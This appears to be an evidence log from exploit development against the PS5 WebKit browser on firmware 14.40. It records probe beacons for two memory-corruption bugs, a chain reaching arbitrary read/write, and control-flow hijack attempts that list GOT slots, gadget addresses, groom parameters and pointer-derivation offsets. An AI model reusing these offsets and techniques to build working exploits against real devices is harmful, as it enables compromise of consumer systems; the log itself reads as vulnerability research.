# Evidence — raw console beacons (retail PS5, firmware 14.40)

All beacons below come from the PS5's User's Guide WebView hitting
`/beacon/P...` on the LAN host. Times are CST, 2026-12-20.

## Bug 2 — p992 ErrorInstance::computeErrorInfo GC re-entrancy

run 1–2 (18:30):

```
18:30:59 P992-START p992
18:30:59 P992-ERRMADE made
18:31:01 P992-START p992
18:31:01 P992-ERRMADE made
```

run 3–4 (21:55, updated upstream-form probe):

```
21:55:12 P992-START p992
21:55:12 P992-ERRMADE made
21:55:33 P992-START p992
21:55:34 P992-ERRMADE made
```

and the repo-guide run (2026-12-20 ~23:59) — 5 consecutive runs all stop the
same way:

```
[BEACON] /beacon/P992-START%20p992
[BEACON] /beacon/P992-ERRMADE%20made
(no P992-STACK)
```

`:err.stack` read never returns. Page dies; the console shows the generic
WebContent crash banner.

### Control — p997 (same 100 MB rope, no `.stack` read)

```
21:57:23 P997-START p997
21:57:23 P997-ERRMADE made (no stack read)
21:57:25 P997-STILL ALIVE 2s later
21:57:25 P997-DONE p997-complete
```

Survives → the death is tied to the stack materialisation, not the ~100 MB of
strings.

## Bug 1 — p994 Proxy handler-traps-cache null deref

18:31 and repo-guide run:

```
18:31:05 P994-START p994
18:31:07 P994-START p994
```

```
[BEACON] /beacon/P994-START%20p994
(no P994-AFTER)
```

Page dies at `proxy.foo`.

## Related negative results (same console, same day)

- FontFace `load()` reclaim probe → `P563-ALL-CLEAN-104` (no leak; fixed on 14.40).
- Canvas `getContext()` reentrancy probe → `P553-TRIGGER same=true` → patched.
- p997 control (above) → survived.

## 2026-12-21 — follow-up chain confirmed on our retail 14.40 (PR #1 probes)

Tuned groom **`?g=400&rounds=4`** was needed on this console (default `g=220, rounds=2`
returned `HIT1 … w16=4545…` → `BAD-P` and stopped).

**p998 (leak + arbitrary read)** — three successful runs:
```
HIT1 iter=16  w16=1000000040c183001000000040c18300  ->  LEAKPTR 0x100083c140
HIT2 iter=139 -> READ-HEX 000f0100001800000000000000000000
HIT1 iter=72  w16=1000000060417b011000000060417b01  ->  LEAKPTR 0x10017b4160
HIT2 iter=155 -> READ-HEX 200e0100001800000000000000000000
HIT1 iter=57  w16=10000000400122011000000040012201  ->  LEAKPTR 0x1001220140
HIT2 iter=598 -> READ-HEX 50fa0000001800000000000000000000
```

**p999 (byte-exact overflow -> OOB array)**:
```
HIT1 iter=7 p=0x1000824140 -> FREED n=100 kept=100 -> ARMED len=4204 delta=4188
-> ARRAY-HIT idx=100 len=1465341783 hex=0x57575757 -> DONE p999-array-hit
```

**p1000 (full chain -> arbitrary R/W)**:
```
FAKEPOS keepK=3 keepBf=0x1001fd2070 fakeIdx=75364 fakeAddr=0x1001fd2390
FAKEBUILT at=0x1001fd2390
ARWREAD true
ARWWRITE true
ARWRETARGET true
ARWRAW persist true
ARWW2 readback true OOB[0] changed true
CHURN c=10
GCOK survived churn=10
DONE p1000-complete
```

---

## 2026-12-22 — control flow: GOT map, longjmp → G1 → sleep, gadget negatives

**p1165 (native-call contract)** — `m_scope = GO-copy` + original Math.cos → `cos0=1`; `m_function = wk_ret` → `surv=1`; `m_function = wk_capture` → crash.
```
P1165-V V=0x830b5db68 wkRet=0x82d8f9c20 wkCap=0x8303b06cb wkPivot=0x8303b06ee
P1165-ADDR cc=0x100078ada0 exe=0x1003323dd0 scope=0x10004f8068 vm=0x1000200000 fC=0x82d90f0a8
P1165-BUF Buf=0x100673c000 go0=0x22a3320000054c0
P1165-TA cos0=1
P1165-TB surv=1
```

**p1178 (the hang — longjmp=GOT[635] → G1=setjmp(GOT[640])+0x1b → sleep(GOT[379]))**:
```
P1178-BASE V=0x80901db68 module=0x805dd0000 errno=0x8055e7890 lkb=0x8055d8000 sleep=0x8195d2850
P1178-CANDS range=620..720 start=635 sleep=0x8195d2850
P1178-TRY i=635 v=0x82e9b6570 g1=0x82e979d3b
        → no further beacon for minutes; PS5 shows "This page isn't responding"
```
(i=620..634 returned or crashed; i=635 hung.)

**p1179 / p1180 / p1183 (14.23 w18-relative LLInt gadgets — all OOM after ARMED)**:
```
P1180-SLOTS V=0x80de8db68 module=0x80ac40000 longjmp=0x80543a570 setjmp=0x8053fdd20 sleep=0x835662850
P1180-GADGETS w18=0x80d7134e9 w18rva=0x2ad34e9 G1=0x8053fdd3b RAXG=0x80d7188b5
P1180-ARMED J=0x1006906000 S=0x1006906400 page=0x1006906500 j38=0x1000200000     → OOM (no RET)
```
```
P1183-GADGETS V=0x827af9b68 longjmp=0x803fba570 setjmp=0x803f7dd20 sleep=0x807f32850 w18=0x82737f4e9 w18rva=0x2ad34e9 G1=0x803f7dd3b RA10=0x8273645f5
P1183-ARMED J=0x10033f4000 h=0x10033f4600 page=0x10033f4700 j18=0x10033f4600 j38=0x1000300000   → OOM (no RET)
```

**p1181 (V-derived pop_rdi — OOM after ARMED, 8 runs)**:
```
P1181-SLOTS V=0x82fbd9b68 module=0x82c98c000 longjmp=0x80b0ae570 sleep=0x8149f2850
P1181-DERIVED popRdi=0x82c99cd82 popRsi=0x82c99334a popRax=0x82c9b0bee storeRax=0x82c9aca7f popRsp=0x82ca15958
P1181-ARMED J=0x1000820000 page=0x1000820500 j38=0x1000200000     → OOM (no RET)
```

**p1182 (14.00 low-12 signature longjmp=GOT[652]/setjmp=GOT[657] — returned, 4 runs)**:
```
P1182-SLOTS V=0x83e7b1b68 errno=0x836493890 longjmp=0x819daef20 setjmp=0x83064e530 sleep=0x836b6e850
P1182-GADGETS G1=0x83064e54b G1lo12=0x54b
P1182-ARMED J=0x1006b6c000 page=0x1006b6c500 j38=0x1000200000
P1182-RET returned after longjmp652 chain
P1182-RESTORE cos0=1
```
→ GOT[652] is not longjmp; 14.00 low-12 signatures do not transfer.

**w18 measurements** (all boots, `w18 = rd(NativeExecutable+0x18)`):
```
p1179 w18=0x80b9834e9   p1180 w18=0x80d7134e9 (w18rva=0x2ad34e9)
p1183 w18=0x82737f4e9   p1187? w18=0x830e374e9  ... low14 always 0x34e9
```
`w18 = V − 0x77A67F` (stable).


**p1184 (confirmation: got[635] = longjmp — invalid RIP → crash)**:
```
P1184-SLOTS V=0x82ff5db68 module=0x82cd10000 longjmp=0x832c02570 setjmp=0x832bc5d20 sleep=0x82235e850
P1184-ARMED J=0x1006a9c000 j0=0x4141414141414000 j38=0x1000200000
→ "out of memory" (WebContent crash) — longjmp jumped to the invalid RIP
```
(3 runs, all OOM; j0 came back as 0x4141414141414000 because JS doubles round
0x4141414141414141; still a non-canonical address.)

**p1185 (G1 → getpid(returns) → invalid ret — expected crash)**:
```
P1185-SLOTS V=... longjmp=GOT[635] setjmp=GOT[640] sleep=GOT[379] getpid=GOT[1]
P1185-ARMED J=... page=... g1=setjmp+0x1b getpid=... j210=0x414141414141
```
